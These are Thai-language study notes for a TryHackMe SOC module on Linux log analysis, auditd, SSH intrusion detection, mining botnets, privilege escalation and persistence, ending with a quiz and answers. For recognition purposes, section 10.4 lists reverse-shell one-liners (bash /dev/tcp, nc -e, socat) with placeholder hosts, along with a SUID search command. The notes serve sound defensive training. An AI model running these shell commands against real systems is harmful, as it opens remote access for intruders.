# โมดูล 10 — Linux Security Monitoring

log ของ Linux และการตามรอยการโจมตีบน server

| # | ห้อง | ระดับ | สิทธิ์ |
|---|---|---|---|
| 10.1 | [Linux Logging for SOC](https://tryhackme.com/room/linuxloggingforsoc) | easy | ฟรี |
| 10.2 | [Linux Threat Detection 1](https://tryhackme.com/room/linuxthreatdetection1) | medium | ฟรี |
| 10.3 | [Linux Threat Detection 2](https://tryhackme.com/room/linuxthreatdetection2) | medium | พรีเมียม |
| 10.4 | [Linux Threat Detection 3](https://tryhackme.com/room/linuxthreatdetection3) | medium | พรีเมียม |

---

## 10.1 Linux Logging for SOC

### ทำงานกับ text log
```bash
less /var/log/syslog
tail -f /var/log/auth.log
grep -i "failed" /var/log/auth.log | wc -l
awk '{print $1,$2,$3,$9}' file | sort | uniq -c
zcat /var/log/auth.log.2.gz | grep Accepted     # ไฟล์ที่ rotate แล้ว
```

### log สำคัญ
| ไฟล์ | เนื้อหา |
|---|---|
| `/var/log/auth.log` (Debian/Ubuntu), `/var/log/secure` (RHEL) | login, sudo, SSH |
| `/var/log/syslog`, `/var/log/messages` | เหตุการณ์ระบบ |
| `/var/log/kern.log` | kernel |
| `/var/log/cron*` | cron (บางระบบอยู่ใน syslog) |
| `/var/log/apt/history.log`, `/var/log/dpkg.log`, `dnf.log` | ติดตั้งโปรแกรม |
| `/var/log/apache2/`, `/var/log/nginx/` | เว็บ |
| `/var/log/wtmp`, `btmp` | อ่านด้วย `last`, `lastb` |
| `~/.bash_history` | คำสั่ง (แก้/ลบได้ เชื่อไม่ได้ทั้งหมด) |

ระบบที่ใช้ systemd: `journalctl -u ssh --since "1 hour ago"`

### Runtime monitoring และ auditd
log ปกติไม่บอกว่ารันคำสั่งอะไร ต้องดักระดับ system call (`execve`, `openat`, `connect`) ด้วย **auditd**, Sysmon for Linux หรือ EDR

```bash
sudo auditctl -w /etc/passwd -p wa -k user_change
sudo auditctl -a always,exit -F arch=b64 -S execve -k exec
sudo ausearch -k exec -i
```
field ที่ใช้บ่อย: `pid`, `ppid`, `auid` (ผู้ใช้ตอน login แม้ sudo แล้วก็ยังตามได้), `exe`, `key`

---

## 10.2 Linux Threat Detection 1 — Initial Access

### ผ่าน SSH
```bash
grep "Failed password" /var/log/auth.log | grep -oE "from [0-9.]+" | sort | uniq -c | sort -nr
grep "Accepted" /var/log/auth.log
```
- ล้มเหลวจำนวนมากแล้ว `Accepted password` จาก IP เดิม = ถูกเจาะ
- `Accepted publickey` จาก IP แปลก = key อาจรั่ว
- ป้องกัน: ใช้ key, ปิด password auth และ root login, fail2ban, จำกัด IP

### ผ่านบริการที่เปิดอยู่
เว็บแอป, VPN, ฐานข้อมูลที่มีช่องโหว่
- ดู access/error log หา payload
- ดู process tree: **web server หรือ database เป็น parent ของ `sh`/`bash`** คือสัญญาณเจาะสำเร็จ
```bash
ps -eo pid,ppid,user,cmd --forest
ausearch -i -x /bin/sh
```

### ช่องทางที่ซับซ้อนกว่า
- **Supply chain** — package หรือ dependency ถูกฝังโค้ด
- **Human-led** — admin รันสคริปต์จากอินเทอร์เน็ต (`curl ... | bash`)

---

## 10.3 Linux Threat Detection 2 — Discovery และเป้าหมายการโจมตี

### คำสั่ง discovery
| ถาม | คำสั่ง |
|---|---|
| ใคร | `id`, `whoami`, `w`, `last` |
| ระบบ | `uname -a`, `cat /etc/os-release`, `lscpu`, `free -h` |
| ผู้ใช้อื่น | `cat /etc/passwd` |
| process/เครือข่าย | `ps aux`, `ss -tulnp`, `ip a` |
| คลาวด์/คอนเทนเนอร์ | อ่าน metadata, `docker ps` |

`lscpu` และ `free` ติดกันมักบอกว่ากำลังประเมินว่าคุ้มขุดเหรียญไหม

### แรงจูงใจ
ขุด crypto, ต่อเข้า botnet (DDoS/proxy), ขโมยข้อมูล, ransomware

### กรณีศึกษาแนว Dota3 (botnet ขุดเหรียญผ่าน SSH)
ลำดับที่ควรมองหา
1. brute force SSH สำเร็จ
2. สำรวจ CPU/หน่วยความจำ
3. เปลี่ยนรหัสผ่าน และเขียนทับ `~/.ssh/authorized_keys` ด้วย key ของผู้โจมตี
4. วางไฟล์ในโฟลเดอร์ซ่อน (เช่น ชื่อขึ้นต้นด้วยจุดใน `/tmp`)
5. ฆ่าโปรแกรมขุดของคู่แข่ง
6. รัน miner และตั้ง cron ให้กลับมาเอง
7. สแกนหา SSH ของเครื่องอื่นต่อ

สัญญาณรวม: CPU พุ่ง, ต่อไป mining pool, process ชื่อเลียนแบบของระบบ

---

## 10.4 Linux Threat Detection 3 — Shell, Privilege, Persistence

### Reverse shell
เครื่องเหยื่อต่อออกไปหาผู้โจมตีแล้วส่ง shell ให้ รูปแบบที่ต้องจำให้ออก
```
bash -i >& /dev/tcp/<ip>/<port> 0>&1
nc <ip> <port> -e /bin/sh
socat TCP:<ip>:<port> EXEC:sh
python3 -c '... socket ... subprocess ...'
```
จับด้วย: `ss -tnp` เห็น shell มีการเชื่อมต่อ, auditd เห็น command line

### Privilege escalation
`sudo -l`, ไฟล์ SUID (`find / -perm -4000 -type f 2>/dev/null`), ช่องโหว่ kernel/โปรแกรม, ไฟล์ตั้งค่าที่เขียนได้, รหัสผ่านในไฟล์
สัญญาณ: process ของผู้ใช้ธรรมดาแตกลูกที่เป็น `root`

### Persistence ตอนเริ่มระบบ
```bash
crontab -l ; ls /etc/cron* /var/spool/cron*
systemctl list-unit-files --state=enabled
ls -lt /etc/systemd/system/
cat /etc/rc.local ~/.bashrc ~/.profile
```

### Persistence ด้วยบัญชี
- ผู้ใช้ใหม่ (`useradd`), ผู้ใช้ UID 0 เพิ่ม
- เพิ่มเข้ากลุ่ม `sudo`/`wheel`
- เพิ่ม key ใน `authorized_keys`
```bash
awk -F: '$3==0 {print $1}' /etc/passwd
grep -E "useradd|usermod|new user" /var/log/auth.log
```

### การโจมตีแบบเจาะจง
ต่างจาก botnet อัตโนมัติ: ผู้โจมตีพิมพ์เอง สำรวจลึก ย้ายไปเครื่องอื่น ลบร่องรอย และเป้าหมายคือข้อมูล — ต้อง escalate

---

## ทบทวน

1. ไฟล์ log SSH บน Ubuntu กับ RHEL อยู่ที่ไหน
2. `nginx` เป็น parent ของ `bash` บ่งบอกอะไร
3. บอกตำแหน่ง persistence บน Linux มา 3 ที่

<details><summary>เฉลย</summary>

1. `/var/log/auth.log` และ `/var/log/secure`
2. บริการเว็บอาจถูกเจาะแล้ว
3. cron, systemd service, `authorized_keys` (หรือ `.bashrc`, บัญชีใหม่)

</details>
